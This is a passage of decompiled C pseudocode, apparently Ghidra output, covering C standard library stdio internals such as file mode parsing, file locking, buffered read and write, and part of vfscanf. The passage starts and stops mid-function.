      __s[0x24] = 0xffffffff;
      puVar2 = PTR___stdio_read_00117e30;
      if ((uVar3 & 8) == 0) {
        syscall();
      }
      bVar7 = DAT_00118501 == '\0';
      *(code **)(__s + 0x14) = __stdio_seek;
      *(code **)(__s + 6) = __stdio_close;
      *(undefined **)(__s + 0x10) = puVar2;
      *(code **)(__s + 0x12) = __stdio_write;
      if (bVar7) {
        __s[0x23] = 0xffffffff;
      }
      pFVar5 = (FILE *)__ofl_add(__s);
      goto LAB_0010fb6e;
    }
  }
  pFVar5 = (FILE *)0x0;
LAB_0010fb6e:
  if (lVar1 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return pFVar5;
}


// ---------------------------------------------------------
// Function: __fmodeflags @ 0010fc10
// ---------------------------------------------------------

uint __fmodeflags(char *param_1)

{
  char cVar1;
  uint uVar2;
  char *pcVar3;
  uint uVar4;
  
  uVar4 = 2;
  pcVar3 = strchr(param_1,0x2b);
  if (pcVar3 == (char *)0x0) {
    uVar4 = (uint)(*param_1 != 'r');
  }
  pcVar3 = strchr(param_1,0x78);
  if (pcVar3 != (char *)0x0) {
    uVar4 = uVar4 | 0x80;
  }
  pcVar3 = strchr(param_1,0x65);
  if (pcVar3 != (char *)0x0) {
    uVar4 = uVar4 | 0x80000;
  }
  cVar1 = *param_1;
  if (cVar1 != 'r') {
    if (cVar1 != 'w') {
      uVar2 = uVar4 | 0x440;
      if (cVar1 != 'a') {
        uVar2 = uVar4 | 0x40;
      }
      return uVar2;
    }
    uVar4 = uVar4 | 0x240;
  }
  return uVar4;
}


// ---------------------------------------------------------
// Function: __lockfile @ 0010fcb0
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010fd5f) */

undefined1  [16] __lockfile(ulong param_1,undefined8 param_2,ulong param_3)

{
  uint *puVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  long *in_FS_OFFSET;
  undefined1 auVar6 [16];
  
  uVar2 = *(uint *)(*in_FS_OFFSET + 0x30);
  uVar4 = 0;
  if ((*(uint *)(param_1 + 0x8c) & 0xbfffffff) != uVar2) {
    puVar1 = (uint *)(param_1 + 0x8c);
    LOCK();
    uVar4 = *(uint *)(param_1 + 0x8c);
    if (uVar4 == 0) {
      *(uint *)(param_1 + 0x8c) = uVar2;
      uVar4 = 0;
    }
    UNLOCK();
    if (uVar4 != 0) {
      LOCK();
      uVar4 = *(uint *)(param_1 + 0x8c);
      if (uVar4 == 0) {
        *(uint *)(param_1 + 0x8c) = uVar2 | 0x40000000;
        uVar4 = 0;
      }
      UNLOCK();
      while (uVar4 != 0) {
        uVar5 = uVar4 | 0x40000000;
        param_1 = (ulong)uVar5;
        if ((uVar4 & 0x40000000) == 0) {
          LOCK();
          uVar3 = *puVar1;
          if (uVar4 == uVar3) {
            *puVar1 = uVar5;
            uVar3 = uVar4;
          }
          UNLOCK();
          if (uVar3 == uVar4) goto LAB_0010fd47;
        }
        else {
LAB_0010fd47:
          param_1 = (ulong)(int)uVar5;
          syscall();
        }
        LOCK();
        uVar4 = *puVar1;
        if (uVar4 == 0) {
          *puVar1 = uVar2 | 0x40000000;
          uVar4 = 0;
        }
        UNLOCK();
      }
    }
    uVar4 = 1;
    param_3 = param_1;
  }
  auVar6._4_4_ = 0;
  auVar6._0_4_ = uVar4;
  auVar6._8_8_ = param_3;
  return auVar6;
}


// ---------------------------------------------------------
// Function: __unlockfile @ 0010fd70
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010fda8) */

undefined1  [16] __unlockfile(long param_1)

{
  uint uVar1;
  ulong uVar2;
  undefined1 auVar3 [16];
  
  LOCK();
  uVar1 = *(uint *)(param_1 + 0x8c);
  *(uint *)(param_1 + 0x8c) = 0;
  uVar2 = (ulong)uVar1;
  UNLOCK();
  if ((uVar1 & 0x40000000) != 0) {
    uVar2 = 0xca;
    param_1 = 1;
    syscall();
  }
  auVar3._8_8_ = param_1;
  auVar3._0_8_ = uVar2;
  return auVar3;
}


// ---------------------------------------------------------
// Function: dummy @ 0010fdc0
// ---------------------------------------------------------

undefined4 dummy(undefined4 param_1)

{
  return param_1;
}


// ---------------------------------------------------------
// Function: __stdio_close @ 0010fdd0
// ---------------------------------------------------------

void __stdio_close(long param_1)

{
  dummy(*(undefined4 *)(param_1 + 0x78));
  syscall();
  __syscall_ret(3);
  return;
}


// ---------------------------------------------------------
// Function: __stdio_read @ 0010fe00
// ---------------------------------------------------------

ulong __stdio_read(uint *param_1,long param_2,ulong param_3)

{
  undefined1 *puVar1;
  ulong uVar2;
  long in_FS_OFFSET;
  long local_48;
  ulong local_40;
  undefined8 local_38;
  long local_30;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  local_30 = *(long *)(param_1 + 0x18);
  local_38 = *(undefined8 *)(param_1 + 0x16);
  local_40 = (param_3 - 1) + (ulong)(local_30 == 0);
  local_48 = param_2;
  if (local_40 == 0) {
    syscall();
    uVar2 = __syscall_ret(0);
  }
  else {
    syscall();
    uVar2 = __syscall_ret(0x13,&local_48,2);
  }
  if ((long)uVar2 < 1) {
    *param_1 = *param_1 | (-(uint)(uVar2 == 0) & 0xfffffff0) + 0x20;
    uVar2 = 0;
  }
  else if (local_40 < uVar2) {
    puVar1 = *(undefined1 **)(param_1 + 0x16);
    *(undefined1 **)(param_1 + 2) = puVar1;
    *(undefined1 **)(param_1 + 4) = puVar1 + (uVar2 - local_40);
    uVar2 = param_3;
    if (*(long *)(param_1 + 0x18) != 0) {
      *(undefined1 **)(param_1 + 2) = puVar1 + 1;
      *(undefined1 *)(param_2 + -1 + param_3) = *puVar1;
    }
  }
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar2;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: __stdio_seek @ 0010ff00
// ---------------------------------------------------------

void __stdio_seek(long param_1,__off_t param_2,int param_3)

{
  lseek(*(int *)(param_1 + 0x78),param_2,param_3);
  return;
}


// ---------------------------------------------------------
// Function: __stdio_write @ 0010ff10
// ---------------------------------------------------------

long __stdio_write(uint *param_1,long param_2,long param_3)

{
  ulong uVar1;
  ulong uVar2;
  int iVar3;
  long lVar4;
  ulong uVar5;
  long *plVar6;
  long *plVar7;
  long in_FS_OFFSET;
  long local_68;
  long local_60;
  long local_58;
  long local_50;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_68 = *(long *)(param_1 + 0xe);
  local_60 = *(long *)(param_1 + 10) - local_68;
  uVar5 = local_60 + param_3;
  if (local_60 == 0) {
    iVar3 = 1;
    plVar7 = &local_58;
  }
  else {
    iVar3 = 2;
    plVar7 = &local_68;
  }
  lVar4 = (long)iVar3;
  local_58 = param_2;
  local_50 = param_3;
  do {
    syscall();
    uVar1 = __syscall_ret(0x14,plVar7,lVar4);
    if (uVar5 == uVar1) {
      lVar4 = *(long *)(param_1 + 0x16);
      *(long *)(param_1 + 0xe) = lVar4;
      *(long *)(param_1 + 8) = *(long *)(param_1 + 0x18) + lVar4;
      *(long *)(param_1 + 10) = lVar4;
      lVar4 = param_3;
LAB_0010ffe4:
      if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
        return lVar4;
      }
                    /* WARNING: Subroutine does not return */
      __stack_chk_fail();
    }
    if ((long)uVar1 < 0) {
      *param_1 = *param_1 | 0x20;
      lVar4 = 0;
      param_1[0xe] = 0;
      param_1[0xf] = 0;
      *(undefined1 (*) [16])(param_1 + 8) = (undefined1  [16])0x0;
      if (iVar3 != 2) {
        lVar4 = param_3 - plVar7[1];
      }
      goto LAB_0010ffe4;
    }
    uVar2 = plVar7[1];
    uVar5 = uVar5 - uVar1;
    plVar6 = plVar7;
    if (uVar2 < uVar1) {
      iVar3 = iVar3 + -1;
      uVar1 = uVar1 - uVar2;
      plVar6 = plVar7 + 2;
      uVar2 = plVar7[3];
      lVar4 = (long)iVar3;
    }
    *plVar6 = *plVar6 + uVar1;
    plVar6[1] = uVar2 - uVar1;
    plVar7 = plVar6;
  } while( true );
}


// ---------------------------------------------------------
// Function: __toread @ 00110050
// ---------------------------------------------------------

int __toread(uint *param_1)

{
  uint uVar1;
  int iVar2;
  
  param_1[0x22] = param_1[0x22] - 1 | param_1[0x22];
  if (*(long *)(param_1 + 10) != *(long *)(param_1 + 0xe)) {
    (**(code **)(param_1 + 0x12))(param_1,0,0);
  }
  uVar1 = *param_1;
  param_1[0xe] = 0;
  param_1[0xf] = 0;
  *(undefined1 (*) [16])(param_1 + 8) = (undefined1  [16])0x0;
  if ((uVar1 & 4) == 0) {
    iVar2 = -(uVar1 >> 4 & 1);
    *(long *)(param_1 + 2) = *(long *)(param_1 + 0x18) + *(long *)(param_1 + 0x16);
    *(long *)(param_1 + 4) = *(long *)(param_1 + 0x18) + *(long *)(param_1 + 0x16);
  }
  else {
    *param_1 = uVar1 | 0x20;
    iVar2 = -1;
  }
  return iVar2;
}


// ---------------------------------------------------------
// Function: __toread_needs_stdio_exit @ 001100d0
// ---------------------------------------------------------

void __toread_needs_stdio_exit(void)

{
  long lVar1;
  long *plVar2;
  
  plVar2 = (long *)__ofl_lock();
  for (lVar1 = *plVar2; lVar1 != 0; lVar1 = *(long *)(lVar1 + 0x70)) {
    close_file(lVar1);
  }
  close_file(dummy_file);
  close_file(dummy);
  close_file(dummy);
  return;
}


// ---------------------------------------------------------
// Function: __towrite @ 001100e0
// ---------------------------------------------------------

undefined8 __towrite(uint *param_1)

{
  long lVar1;
  
  param_1[0x22] = param_1[0x22] - 1 | param_1[0x22];
  if ((*param_1 & 8) == 0) {
    lVar1 = *(long *)(param_1 + 0x16);
    *(undefined1 (*) [16])(param_1 + 2) = (undefined1  [16])0x0;
    *(long *)(param_1 + 0xe) = lVar1;
    *(long *)(param_1 + 8) = *(long *)(param_1 + 0x18) + lVar1;
    *(long *)(param_1 + 10) = lVar1;
    return 0;
  }
  *param_1 = *param_1 | 0x20;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: __towrite_needs_stdio_exit @ 00110140
// ---------------------------------------------------------

void __towrite_needs_stdio_exit(void)

{
  long lVar1;
  long *plVar2;
  
  plVar2 = (long *)__ofl_lock();
  for (lVar1 = *plVar2; lVar1 != 0; lVar1 = *(long *)(lVar1 + 0x70)) {
    close_file(lVar1);
  }
  close_file(dummy_file);
  close_file(dummy);
  close_file(dummy);
  return;
}


// ---------------------------------------------------------
// Function: __uflow @ 00110150
// ---------------------------------------------------------

int __uflow(_IO_FILE *param_1)

{
  int iVar1;
  uint uVar2;
  long lVar3;
  long in_FS_OFFSET;
  byte local_11;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = __toread();
  if (iVar1 == 0) {
    lVar3 = (*(code *)param_1->_IO_buf_end)(param_1,&local_11,1);
    if (lVar3 == 1) {
      uVar2 = (uint)local_11;
      goto LAB_0011018a;
    }
  }
  uVar2 = 0xffffffff;
LAB_0011018a:
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar2;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: __ofl_add @ 001101b0
// ---------------------------------------------------------

long __ofl_add(long param_1)

{
  long lVar1;
  long *plVar2;
  
  plVar2 = (long *)__ofl_lock();
  lVar1 = *plVar2;
  *(long *)(param_1 + 0x70) = lVar1;
  if (lVar1 != 0) {
    *(long *)(lVar1 + 0x68) = param_1;
  }
  *plVar2 = param_1;
  __ofl_unlock();
  return param_1;
}


// ---------------------------------------------------------
// Function: arg_n @ 001101e0
// ---------------------------------------------------------

undefined8 arg_n(undefined8 *param_1,uint param_2)

{
  bool bVar1;
  uint uVar2;
  long in_FS_OFFSET;
  undefined8 *puStack_20;
  
  puStack_20 = (undefined8 *)param_1[1];
  if (param_2 < 2) {
LAB_001102b0:
    uVar2 = (uint)*param_1;
LAB_00110268:
    if (uVar2 < 0x30) {
      puStack_20 = (undefined8 *)((ulong)uVar2 + param_1[2]);
    }
    if (*(long *)(in_FS_OFFSET + 0x28) == *(long *)(in_FS_OFFSET + 0x28)) {
      return *puStack_20;
    }
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  bVar1 = false;
  uVar2 = (uint)*param_1;
LAB_00110230:
  if (uVar2 < 0x30) goto LAB_00110220;
  if ((param_2 & 1) != 0) goto LAB_00110250;
  puStack_20 = puStack_20 + 1;
  for (param_2 = param_2 - 1; param_2 != 1; param_2 = param_2 - 2) {
LAB_00110250:
    puStack_20 = puStack_20 + 2;
  }
  if (bVar1) goto LAB_00110268;
  goto LAB_001102b0;
LAB_00110220:
  param_2 = param_2 - 1;
  uVar2 = uVar2 + 8;
  bVar1 = true;
  if (param_2 == 1) goto LAB_00110268;
  goto LAB_00110230;
}


// ---------------------------------------------------------
// Function: vfscanf @ 001102c0
// ---------------------------------------------------------

int vfscanf(FILE *__s,char *__format,__gnuc_va_list __arg)

{
  byte *pbVar1;
  ulong uVar2;
  uint *puVar3;
  byte bVar4;
  long lVar5;
  long lVar6;
  long lVar7;
  long lVar8;
  long lVar9;
  bool bVar10;
  byte bVar11;
  int iVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  byte *pbVar16;
  char *pcVar17;
  double dVar18;
  size_t sVar19;
  longdouble *plVar20;
  byte bVar21;
  uint *puVar22;
  bool bVar23;
  int iVar24;
  byte *pbVar25;
  ulong uVar26;
  int iVar27;
  ulong uVar28;
  undefined8 uVar29;
  undefined8 *puVar30;
  uint uVar31;
  char *pcVar32;
  long in_FS_OFFSET;
  bool bVar33;
  bool bVar34;
  bool bVar35;
  longdouble in_ST0;
  longdouble lVar36;
  longdouble in_ST1;
  longdouble in_ST2;
  longdouble in_ST3;
  longdouble in_ST4;
  longdouble in_ST5;
  longdouble in_ST6;
  longdouble in_ST7;
  uint uVar37;
  uint uVar38;
  longdouble *local_190;
  int local_184;
  longdouble *local_180;
  longdouble *local_178;
  char local_155;
  float local_154;
  mbstate_t local_150;
  char local_148;
  uint auStack_147 [2];
  undefined1 local_13e [4];
  undefined1 local_13a;
  uint auStack_137 [4];
  undefined1 local_127;
  bool local_11a;
  bool local_ea;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  if (*(int *)((long)&__s->_lock + 4) < 0) {
    if (__s->_IO_read_ptr == (char *)0x0) {
      __toread();
      iVar27 = -1;
      if (__s->_IO_read_ptr == (char *)0x0) goto LAB_001103a9;
    }
    bVar11 = *__format;
    if (bVar11 == 0) {
      iVar27 = 0;
      goto LAB_001103a9;
    }
    iVar12 = 0;
LAB_00110315:
    pcVar32 = (char *)0x0;
    iVar27 = 0;
    do {
      pbVar25 = (byte *)__format;
      if ((bVar11 - 9 < 5) || (bVar11 == 0x20)) {
        for (; (pbVar25[1] - 9 < 5 || (pbVar25[1] == 0x20)); pbVar25 = pbVar25 + 1) {
        }
        __shlim(__s,0);
        do {
          pbVar16 = (byte *)__s->_IO_read_ptr;
          if (pbVar16 == (byte *)__s->__pad5) {
            uVar14 = __shgetc(__s);
          }
          else {
            __s->_IO_read_ptr = (char *)(pbVar16 + 1);
            uVar14 = (uint)*pbVar16;
          }
        } while ((uVar14 - 9 < 5) || (uVar14 == 0x20));
        pcVar17 = __s->_IO_read_ptr;
        lVar6._0_4_ = __s->_mode;
        lVar6._4_1_ = __s->_unused2[0];
        lVar6._5_1_ = __s->_unused2[1];
        lVar6._6_1_ = __s->_unused2[2];
        lVar6._7_1_ = __s->_unused2[3];
        if (-1 < lVar6) {
          pcVar17 = pcVar17 + -1;
          __s->_IO_read_ptr = pcVar17;
        }
LAB_0011045f:
        pcVar32 = pcVar17 + (long)(pcVar32 +
                                  (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end));
      }
      else {
        if ((bVar11 != 0x25) || (bVar11 = ((byte *)__format)[1], bVar11 == 0x25)) {
          __shlim(__s,0);
          uVar14 = (uint)(byte)*__format;
          if (*__format == 0x25) {
            pbVar25 = (byte *)__format + 1;
            do {
              pbVar16 = (byte *)__s->_IO_read_ptr;
              if (pbVar16 == (byte *)__s->__pad5) {
                uVar13 = __shgetc(__s);
              }
              else {
                __s->_IO_read_ptr = (char *)(pbVar16 + 1);
                uVar13 = (uint)*pbVar16;
              }
            } while ((uVar13 - 9 < 5) || (uVar13 == 0x20));
            uVar14 = (uint)((byte *)__format)[1];
          }
          else {
            pbVar16 = (byte *)__s->_IO_read_ptr;
            if (pbVar16 == (byte *)__s->__pad5) {
              uVar13 = __shgetc(__s);
              uVar14 = (uint)(byte)*__format;
            }
            else {
              __s->_IO_read_ptr = (char *)(pbVar16 + 1);
              uVar13 = (uint)*pbVar16;
            }
          }
          if (uVar14 == uVar13) {
            pcVar17 = __s->_IO_read_ptr;
            goto LAB_0011045f;
          }
          lVar5._0_4_ = __s->_mode;
          lVar5._4_1_ = __s->_unused2[0];
          lVar5._5_1_ = __s->_unused2[1];
          lVar5._6_1_ = __s->_unused2[2];
          lVar5._7_1_ = __s->_unused2[3];
          if (-1 < lVar5) {
            __s->_IO_read_ptr = __s->_IO_read_ptr + -1;
          }
          if (((int)uVar13 < 0) && (iVar27 == 0)) {
            iVar27 = -1;
          }
          break;
        }
        if (bVar11 == 0x2a) {
          uVar14 = (uint)((byte *)__format)[2];
          pbVar16 = (byte *)__format + 2;
          local_190 = (longdouble *)0x0;
          uVar13 = ((byte *)__format)[2] - 0x30;
        }
        else {
          uVar14 = (uint)bVar11;
          uVar13 = bVar11 - 0x30;
          if ((uVar13 < 10) && (((byte *)__format)[2] == 0x24)) {
            local_190 = (longdouble *)arg_n(__arg);
            uVar14 = (uint)((byte *)__format)[3];
            pbVar16 = (byte *)__format + 3;
            uVar13 = ((byte *)__format)[3] - 0x30;
          }
          else {
            pbVar16 = (byte *)__format + 1;
                    /* WARNING: Load size is inaccurate */
            uVar31 = *__arg;
            if (uVar31 < 0x30) {
              puVar30 = (undefined8 *)((ulong)uVar31 + *(long *)((long)__arg + 0x10));
              *(uint *)__arg = uVar31 + 8;
            }
            else {
              puVar30 = *(undefined8 **)((long)__arg + 8);
              *(undefined8 **)((long)__arg + 8) = puVar30 + 1;
            }
            local_190 = (longdouble *)*puVar30;
          }
        }
        iVar24 = 0;
        while (uVar13 < 10) {
          pbVar16 = pbVar16 + 1;
          iVar24 = (uVar14 - 0x30) + iVar24 * 10;
          uVar14 = (uint)*pbVar16;
          uVar13 = *pbVar16 - 0x30;
        }
        bVar33 = (char)uVar14 == 'm';
        if (bVar33) {
          local_180 = (longdouble *)0x0;
          pbVar16 = pbVar16 + 1;
          local_178 = (longdouble *)0x0;
        }
        bVar34 = local_190 != (longdouble *)0x0;
        bVar10 = bVar33 && bVar34;
        bVar11 = *pbVar16;
        pbVar25 = pbVar16 + 1;
        if (bVar11 < 0x6b) {
          if (0x52 < bVar11) {
            if ((1L << (bVar11 + 0xad & 0x3f) & 0x5f4121U) == 0) {
              if (bVar11 == 0x6a) {
                local_184 = 3;
                bVar11 = pbVar16[1];
              }
              else {
                if (bVar11 != 0x68) goto LAB_00110590;
                bVar11 = pbVar16[1];
                local_184 = -1;
                if (bVar11 == 0x68) {
                  local_184 = -2;
                  bVar11 = pbVar16[2];
                  pbVar25 = pbVar16 + 2;
                }
              }
              goto LAB_0011071c;
            }
            if ((bVar11 & 0x2f) == 3) goto LAB_001107f0;
            if (bVar11 == 99) {
              local_184 = 0;
              goto LAB_001108a2;
            }
            local_184 = 0;
LAB_00110744:
            pbVar25 = pbVar16;
            if (bVar11 != 0x5b) goto LAB_00110814;
            goto LAB_0011074f;
          }
          if (bVar11 != 0x4c) {
            if (bVar11 < 0x4d) {
              if (bVar11 == 0x43) {
                local_184 = 1;
                goto LAB_001108a2;
              }
              if (bVar11 < 0x44) {
                if (bVar11 == 0x41) {
                  bVar11 = 0x41;
                  local_184 = 0;
                  goto LAB_00110814;
                }
              }
              else if ((byte)(bVar11 + 0xbb) < 3) goto LAB_00110d91;
            }
            goto LAB_00110590;
          }
          local_184 = 2;
          bVar11 = pbVar16[1];
LAB_0011071c:
          pbVar16 = pbVar25;
          if ((bVar11 & 0x2f) == 3) {
LAB_001107f0:
            bVar11 = bVar11 | 0x20;
            if (bVar11 == 99) {
              local_184 = 1;
              goto LAB_001108a2;
            }
            if (bVar11 != 0x6e) {
              local_184 = 1;
              goto LAB_00110814;
            }
            pbVar25 = pbVar16;
            if (local_190 != (longdouble *)0x0) {
switchD_00110cd2_caseD_1:
              *(char **)local_190 = pcVar32;
              pbVar25 = pbVar16;
            }
          }
          else {
            if (bVar11 == 99) {
LAB_001108a2:
              bVar11 = 99;
              pbVar25 = pbVar16;
              if (iVar24 < 1) {
                iVar24 = 1;
              }
              goto LAB_0011074f;
            }
            if (bVar11 != 0x6e) goto LAB_00110744;
            if (local_190 != (longdouble *)0x0) {
              switch(local_184) {
              case 0:
                goto switchD_00110cd2_caseD_0;
              case 1:
              case 3:
                goto switchD_00110cd2_caseD_1;
              case -2:
                *(char *)local_190 = (char)pcVar32;
                break;
              case -1:
                *(short *)local_190 = (short)pcVar32;
              }
            }
          }
          goto switchD_00110cd2_caseD_2;
        }
        if (0xe < (byte)(bVar11 + 0x94)) goto LAB_00110590;
        uVar28 = 1L << (bVar11 + 0x94 & 0x3f);
        if ((uVar28 & 0x129c) == 0) {
          if ((uVar28 & 0x4100) == 0) {
            if ((uVar28 & 1) == 0) goto LAB_00110590;
            if (pbVar16[1] == 0x6c) {
              local_184 = 3;
              bVar11 = pbVar16[2];
              pbVar25 = pbVar16 + 2;
              goto LAB_0011071c;
            }
          }
          local_184 = 1;
          bVar11 = pbVar16[1];
          goto LAB_0011071c;
        }
        if (bVar11 == 0x6e) {
          pbVar25 = pbVar16;
          if (local_190 != (longdouble *)0x0) {
switchD_00110cd2_caseD_0:
            *(float *)local_190 = SUB84(pcVar32,0);
          }
          goto switchD_00110cd2_caseD_2;
        }
LAB_00110d91:
        local_184 = 0;
LAB_00110814:
        __shlim(__s,0);
        do {
          pbVar25 = (byte *)__s->_IO_read_ptr;
          if (pbVar25 == (byte *)__s->__pad5) {
            uVar14 = __shgetc(__s);
          }
          else {
            __s->_IO_read_ptr = (char *)(pbVar25 + 1);
            uVar14 = (uint)*pbVar25;
          }
        } while ((uVar14 - 9 < 5) || (uVar14 == 0x20));
        pcVar17 = __s->_IO_read_ptr;
        lVar8._0_4_ = __s->_mode;
        lVar8._4_1_ = __s->_unused2[0];
        lVar8._5_1_ = __s->_unused2[1];
        lVar8._6_1_ = __s->_unused2[2];
        lVar8._7_1_ = __s->_unused2[3];
        if (-1 < lVar8) {
          pcVar17 = pcVar17 + -1;
          __s->_IO_read_ptr = pcVar17;
        }
        pcVar32 = pcVar17 + (long)(pcVar32 +
                                  (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end));
        pbVar25 = pbVar16;
LAB_0011074f:
        __shlim(__s);
        if (__s->_IO_read_ptr == (char *)__s->__pad5) {
          iVar15 = __shgetc(__s);
          lVar36 = in_ST0;
          if (-1 < iVar15) goto LAB_0011077b;
LAB_00110590:
          if (iVar27 == 0) {
            iVar27 = -1;
          }
          goto LAB_0011059a;
        }
        __s->_IO_read_ptr = __s->_IO_read_ptr + 1;
        lVar36 = in_ST0;
LAB_0011077b:
        lVar7._0_4_ = __s->_mode;
        lVar7._4_1_ = __s->_unused2[0];
        lVar7._5_1_ = __s->_unused2[1];
        lVar7._6_1_ = __s->_unused2[2];
        lVar7._7_1_ = __s->_unused2[3];
        if (-1 < lVar7) {
          __s->_IO_read_ptr = __s->_IO_read_ptr + -1;
        }
        in_ST0 = lVar36;
        switch(bVar11) {
        case 0x41:
        case 0x45:
        case 0x46:
        case 0x47:
        case 0x61:
        case 0x65:
        case 0x66:
        case 0x67:
          in_ST0 = in_ST1;
          in_ST1 = in_ST2;
          in_ST2 = in_ST3;
          in_ST3 = in_ST4;
          in_ST4 = in_ST5;
          in_ST5 = in_ST6;
          in_ST6 = in_ST7;
          __floatscan(__s,local_184,0);
          pcVar17 = __s->_IO_read_ptr + (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end);
          if (pcVar17 == (char *)0x0) goto LAB_0011059a;
          in_ST7 = in_ST6;
          if (local_190 == (longdouble *)0x0) goto LAB_00110d4b;
          if (local_184 == 1) {
            *(double *)local_190 = (double)lVar36;
            pcVar17 = __s->_IO_read_ptr + (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end);
            goto switchD_00110ba7_caseD_2;
          }
          if (local_184 == 2) {
            *local_190 = lVar36;
            pcVar32 = __s->_IO_read_ptr +
                      (long)(pcVar32 + (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end));
          }
          else {
            if (local_184 != 0) goto switchD_00110ba7_caseD_2;
            *(float *)local_190 = (float)lVar36;
            pcVar32 = __s->_IO_read_ptr +
                      (long)(pcVar32 + (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end));
          }
          goto LAB_001108e0;
        default:
switchD_001107a8_caseD_42:
          pcVar17 = __s->_IO_read_ptr + (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end);
          goto LAB_001108cf;
        case 0x58:
        case 0x70:
        case 0x78:
          dVar18 = (double)__intscan(__s,0x10,0,0xffffffffffffffff);
          pcVar17 = __s->_IO_read_ptr + (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end);
          if (pcVar17 == (char *)0x0) goto LAB_0011059a;
          in_ST0 = lVar36;
          if (bVar11 == 0x70) {
            if (local_190 != (longdouble *)0x0) {
              *(double *)local_190 = dVar18;
              pcVar32 = __s->_IO_read_ptr +
                        (long)(pcVar32 + (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end));
              goto LAB_001108e0;
            }
            goto LAB_00110d4b;
          }
          goto LAB_00110b7d;
        case 0x5b:
        case 99:
        case 0x73:
          if ((bVar11 & 0xef) == 99) {
            memset(&local_148,-1,0x101);
            local_148 = '\0';
            uVar28 = (ulong)(iVar24 + 1);
            in_ST0 = lVar36;
            if (bVar11 == 0x73) {
              local_13e = (undefined1  [4])0x0;
              uVar28 = 0x1f;
              local_13a = 0;
              local_127 = 0;
            }
          }
          else {
            bVar35 = pbVar25[1] == 0x5e;
            if (bVar35) {
              pbVar25 = pbVar25 + 2;
            }
            else {
              pbVar25 = pbVar25 + 1;
            }
            memset(&local_148,(uint)bVar35,0x101);
            bVar21 = *pbVar25;
            local_148 = '\0';
            in_ST0 = lVar36;
            if (bVar21 == 0x2d) {
              bVar21 = pbVar25[1];
              local_11a = !bVar35;
LAB_00111158:
              pbVar25 = pbVar25 + 1;
              if (bVar21 != 0x5d) goto LAB_00110df1;
            }
            else {
              if (bVar21 == 0x5d) {
                bVar21 = pbVar25[1];
                local_ea = !bVar35;
                goto LAB_00111158;
              }
LAB_00110df1:
              bVar23 = !bVar35;
              pbVar16 = pbVar25;
              do {
                if (bVar21 == 0) goto LAB_00110590;
                bVar4 = pbVar16[1];
                if (bVar21 == 0x2d) {
                  pbVar25 = pbVar16 + 1;
                  if ((bVar4 == 0) || (bVar4 == 0x5d)) {
                    *(bool *)((long)auStack_147 + (ulong)*pbVar16) = bVar23;
                    if (bVar4 != 0x5d) goto LAB_00110590;
                    uVar28 = 0x1f;
                    goto LAB_00110a27;
                  }
                  bVar21 = pbVar16[-1];
                  uVar28 = (ulong)bVar21;
                  uVar13 = (uint)bVar21;
                  uVar14 = (uint)bVar4;
                  if (bVar21 < uVar14) {
                    if (0xe < (bVar4 - 1) - (uint)bVar21) {
                      puVar22 = (uint *)((long)auStack_147 + uVar28);
                      uVar31 = (uint)bVar4 - (uint)bVar21;
                      uVar13 = CONCAT22(CONCAT11(bVar35,bVar35),CONCAT11(bVar35,bVar35));
                      uVar37 = uVar13 ^ 0x1010101;
                      uVar38 = uVar13 ^ 0x1010101;
                      uVar13 = uVar13 ^ 0x1010101;
                      puVar3 = puVar22 + (ulong)(uVar31 >> 4) * 4;
                      if (((ulong)(uVar31 >> 4) * 0x10 & 0x10) == 0) goto LAB_00111080;
                      *puVar22 = uVar38;
                      *(uint *)((long)auStack_147 + uVar28 + 4) = uVar13;
                      *(uint *)((long)auStack_147 + uVar28 + 8) = uVar37;
                      *(uint *)(local_13e + uVar28 + 3) = uVar37;
                      for (puVar22 = (uint *)((long)auStack_137 + uVar28); puVar3 != puVar22;
                          puVar22 = puVar22 + 8) {
LAB_00111080:
                        *puVar22 = uVar38;
                        puVar22[1] = uVar13;
                        puVar22[2] = uVar37;
                        puVar22[3] = uVar37;
                        puVar22[4] = uVar38;
                        puVar22[5] = uVar13;
                        puVar22[6] = uVar37;
                        puVar22[7] = uVar37;
                      }
                      if ((uVar31 & 0xf) == 0) goto LAB_001110bd;
                      uVar13 = (uint)bVar21 + (uVar31 & 0xfffffff0);
                    }
                    pcVar17 = &local_148 + (int)(uVar13 + 1);
                    iVar15 = (int)pcVar17;
                    do {
                      *pcVar17 = bVar23;
                      pcVar17 = pcVar17 + 1;
                    } while ((int)((uVar13 - iVar15) + (int)pcVar17) < (int)(uint)bVar4);
                  }
LAB_001110bd:
                  pbVar1 = pbVar16 + 2;
                  pbVar16 = pbVar25;
                  bVar21 = *pbVar1;
                }
                else {
                  uVar14 = (uint)*pbVar16;
                  bVar21 = bVar4;
                }
                pbVar25 = pbVar16 + 1;
                (&local_148)[(int)(uVar14 + 1)] = bVar23;
                pbVar16 = pbVar25;
              } while (bVar21 != 0x5d);
            }
            uVar28 = 0x1f;
          }
LAB_00110a27:
          if (local_184 != 1) {
            if (bVar10) {
              plVar20 = (longdouble *)malloc(uVar28);
